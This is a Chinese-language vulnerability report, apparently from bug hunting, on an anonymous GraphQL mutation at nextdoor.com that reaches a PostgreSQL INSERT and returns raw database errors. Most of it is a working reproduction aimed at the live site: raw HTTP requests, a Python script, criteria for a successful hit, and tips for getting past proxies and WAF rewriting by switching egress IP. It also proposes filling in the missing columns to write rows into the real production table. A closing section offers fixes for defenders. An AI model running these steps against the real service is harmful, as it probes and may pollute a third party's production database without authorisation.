# Nextdoor 主站 /api/gql/ registerAnonymousDeviceToken：匿名可写 + PostgreSQL 错误原样回显

## 一句话
`https://nextdoor.com/api/gql/` 的 `registerAnonymousDeviceToken` mutation 不要求登录态，匿名请求（只带服务端自己下发的 csrftoken 做双提交）即可进入应用层并执行到数据库 INSERT；参数缺必填列时，服务端把 PostgreSQL 约束错误原文（表名 + 列名 + 整行插入值 + sentry_event_id）返回给客户端。

## 前置条件
- HTTPS 可直连 `nextdoor.com`（443），无需代理亦可。
- **不需要**账号、登录 Cookie、Authorization、API Token。
- 需要匿名会话拿到的 `csrftoken`（Django 风格双提交校验：Cookie `csrftoken` 与请求头 `x-csrftoken` 必须同值）。
- 请求必须带 `Origin: https://nextdoor.com`（CSRF 校验的一部分）。
- 本机若有 TUN / fake-IP DNS / 全局代理，curl 一律加 `--noproxy '*'`；必要时先 DoH 取真实 A 再 `--resolve` 钉住。

## 步骤 0：匿名取 csrftoken
```http
GET /login/ HTTP/2
Host: nextdoor.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36
```
实测响应：
```http
HTTP/2 200
Set-Cookie: csrftoken=<v>; ...
Set-Cookie: WE=...; ...
Set-Cookie: DAID=...; ...
```

## 步骤 1：发 mutation（无任何登录态）
```http
POST /api/gql/ HTTP/2
Host: nextdoor.com
Content-Type: application/json
x-csrftoken: <v>
Cookie: csrftoken=<v>
Origin: https://nextdoor.com
Referer: https://nextdoor.com/
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36

{"query":"mutation T($params: AnonymousDeviceTokenInput!){ registerAnonymousDeviceToken(input: $params){ success } }","variables":{"params":{"deviceToken":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","platform":1}}}
```

实测响应（HTTP/2 **500**）：
```json
{
  "errors": [
    {
      "message": "null value in column \"app_version_number\" of relation \"web_pushnotificationdevicetoken\" violates not-null constraint\nDETAIL:  Failing row contains (287355939, null, 1, aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa, 2026-11-06 20:51:36.625504+00, 2026-11-06 20:51:36.625515+00, 1, 1, null, {}, 1).",
      "locations": [{"line": 1, "column": 78}],
      "path": ["registerAnonymousDeviceToken"],
      "error_code": -1
    }
  ],
  "sentry_event_id": "2017b587988d4283adc1266561cfaceb"
}
```

## 判据（命中）
三条同时成立：
1. HTTP **500**（不是 401/403，也不是 200）；
2. `errors[0].message` 含 `violates not-null constraint` + `of relation "web_pushnotificationdevicetoken"`；
3. 含 `DETAIL:  Failing row contains (...)`，且花括号内能看到本次提交的 `platform` / `deviceToken` 值与数据库时间戳；
4. （附加）body 顶层有 `sentry_event_id`。

## 判据（不成立）
- 返回 401 / `error_code: 1001` / `{"message":"Authentication Error"}` → 端点已补鉴权，本结论失效。
- 500 但错误消息被裁剪成通用文案（无表名/无 DETAIL）→ 仅剩"匿名可达持久层"，不构成 schema 泄露。
- 403 / `CSRF verification failed` → csrftoken 不匹配或未带 Origin，重取再试。

## 泄露内容与价值
| 维度 | 泄露内容 | 用途 |
|---|---|---|
| 表名 | `web_pushnotificationdevicetoken` | 确认推送设备令牌表，定位数据面 |
| 违反列 | `app_version_number` | 推断必填字段；补齐即可尝试完成 INSERT |
| 列顺序 + 当前值 | `(287355939, null, 1, aaaa…, ts1, ts2, 1, 1, null, {}, 1)` | 按列序还原表结构；自增 id 可粗判序列水位 |
| 时间戳 | `2026-11-06 20:51:36.625504+00` / `.625515+00` | 确认 created/updated 两列及写入时区 |
| 运维信息 | `sentry_event_id` | 后端用 Sentry 采集异常但未屏蔽错误体 |

## 匿名写面的含义
错误发生在 PostgreSQL 的 `INSERT` 阶段（约束校验），说明请求**已经越过身份鉴权**进入业务逻辑与持久层，而不是在网关被拦。也就是说：
- 攻击者无需账号即可构造写请求；
- 缺字段只导致写入失败，补齐必填字段后存在"匿名写入任意 device token"的可能（本条未验证成功插入，勿直接宣称已可写入）；
- 反复写入可污染推送设备注册表，或用于枚举表结构与写入配额。

## 延伸测试（未在本条验证）
按 `DETAIL` 的列顺序逐列补齐必填字段（重点 `app_version_number`）后再发，观察是否由 500 变为 `{"data":{"registerAnonymousDeviceToken":{"success":true}}}`。注意这会向真实表落数据，控制测试量与内容，避免批量污染。

## 最小 Python 复现
```python
import requests

s = requests.Session()
s.trust_env = False  # 绕开本机代理/TUN

s.get("https://nextdoor.com/login/", timeout=20)
tok = s.cookies.get("csrftoken")

payload = {
    "query": "mutation T($params: AnonymousDeviceTokenInput!){ registerAnonymousDeviceToken(input: $params){ success } }",
    "variables": {"params": {"deviceToken": "a" * 64, "platform": 1}},
}
r = s.post(
    "https://nextdoor.com/api/gql/",
    timeout=20,
    headers={
        "Content-Type": "application/json",
        "Origin": "https://nextdoor.com",
        "Referer": "https://nextdoor.com/",
        "x-csrftoken": tok,
    },
    json=payload,
)
print(r.status_code)
print(r.text[:2000])
```

## 失败时的常见原因
- **只发 JSON 不带 csrftoken**：被 CSRF 中间件拦在应用层之前，拿不到数据库错误。
- **csrftoken 与请求头不同值**：直接 403；注意从同 host、同会话取。
- **没带 Origin / Referer**：部分 CSRF 实现会拒。
- **响应被 CDN/WAF 改写成通用 5xx 页**：检查是否还有 `sentry_event_id` 与 PostgreSQL 原文；必要时换出口 IP 再试。
- **本机 fake-IP 把 TLS 解到错误后端**：加 `--noproxy '*'`；先 DoH 拿真实 A 再 `--resolve`。
- **端点/字段改名**：直接对 `/api/gql/` 发 introspection 通常受限，只能从已捕获的前端 JS / GraphQL 请求里拿 mutation 名，本条目名不要臆改。

## 修复建议（给防守方）
- GraphQL 错误序列化统一裁剪：不要把数据库驱动的原始异常 message/DETAIL 传回客户端，只保留内部 trace id。
- `registerAnonymousDeviceToken` 若确需匿名，应对 `AnonymousDeviceTokenInput` 做完整字段校验后再进 DB，减少"半行插入"路径；并加限流。
- 关闭生产环境的 `sentry_event_id` 直接外露（或至少与用户无关联）。